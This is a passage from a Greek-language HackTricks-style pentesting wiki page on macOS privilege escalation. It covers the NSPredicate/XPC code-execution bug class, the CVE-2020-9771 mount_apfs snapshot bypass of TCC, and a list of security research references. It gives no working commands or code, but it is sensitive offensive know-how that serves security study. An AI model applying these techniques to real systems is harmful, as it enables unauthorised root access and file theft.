Πολλαπλοί δαίμονες της Apple δέχονται αντικείμενα **NSPredicate** μέσω XPC και επικυρώνουν μόνο το πεδίο `expressionType`, το οποίο ελέγχεται από τον εισβολέα. Δημιουργώντας ένα κατηγόρημα που αξιολογεί αυθαίρετους selectors, μπορείτε να επιτύχετε **εκτέλεση κώδικα σε υπηρεσίες XPC με δικαιώματα root/συστήματος** (π.χ., `coreduetd`, `contextstored`). Σε συνδυασμό με αρχική διαφυγή από το sandbox μιας εφαρμογής, αυτό παρέχει **κλιμάκωση προνομίων χωρίς προτροπές προς τον χρήστη**. Αναζητήστε τελικά σημεία XPC που αποσειριοποιούν κατηγορήματα και δεν διαθέτουν ισχυρό visitor.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - Κλιμάκωση προνομίων root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - Παράκαμψη TCC και κλιμάκωση προνομίων μέσω mount_apfs

**Οποιοσδήποτε χρήστης** (ακόμη και χρήστες χωρίς προνόμια) μπορεί να δημιουργήσει και να προσαρτήσει ένα στιγμιότυπο του Time Machine με `-o noowners` και να **αποκτήσει πρόσβαση σε ΟΛΑ τα αρχεία** αυτού του στιγμιότυπου, παρακάμπτοντας τους ελέγχους ιδιοκτησίας στον ενεργό τόμο. Το μόνο απαιτούμενο προνόμιο είναι η εφαρμογή που χρησιμοποιείται (όπως το `Terminal`) να έχει **Πλήρη πρόσβαση στον δίσκο** (`kTCCServiceSystemPolicyAllfiles`).

Οι εντολές και η πλήρης επεξήγηση βρίσκονται στη σελίδα παρακάμψεων του TCC:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Ευαίσθητες πληροφορίες

Αυτό μπορεί να χρησιμεύσει για την κλιμάκωση προνομίων:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Pentest Partners - 2025, η χρονιά του Infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: Κλιμάκωση τοπικών προνομίων στο AWS Client VPN για macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: Κλιμάκωση προνομίων στο macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Παράκαμψη SIP «Migraine» της Microsoft (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - Νέα κατηγορία σφαλμάτων κλιμάκωσης προνομίων σε macOS και iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Υφαρπαγή LaunchDaemon: κλιμάκωση προνομίων και διατήρηση πρόσβασης μέσω μη ασφαλών δικαιωμάτων φακέλων](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [Κλιμάκωση τοπικών προνομίων στο macOS μέσω του καταλόγου .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: κακόβουλο λογισμικό macOS που μεταμφιέζεται σε εφαρμογή διαχείρισης πρόχειρου](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - Το MacSync στο μικροσκόπιο](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Έγχυση εντολών root στο macOS μέσω του FAM στο Proofpoint ITM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
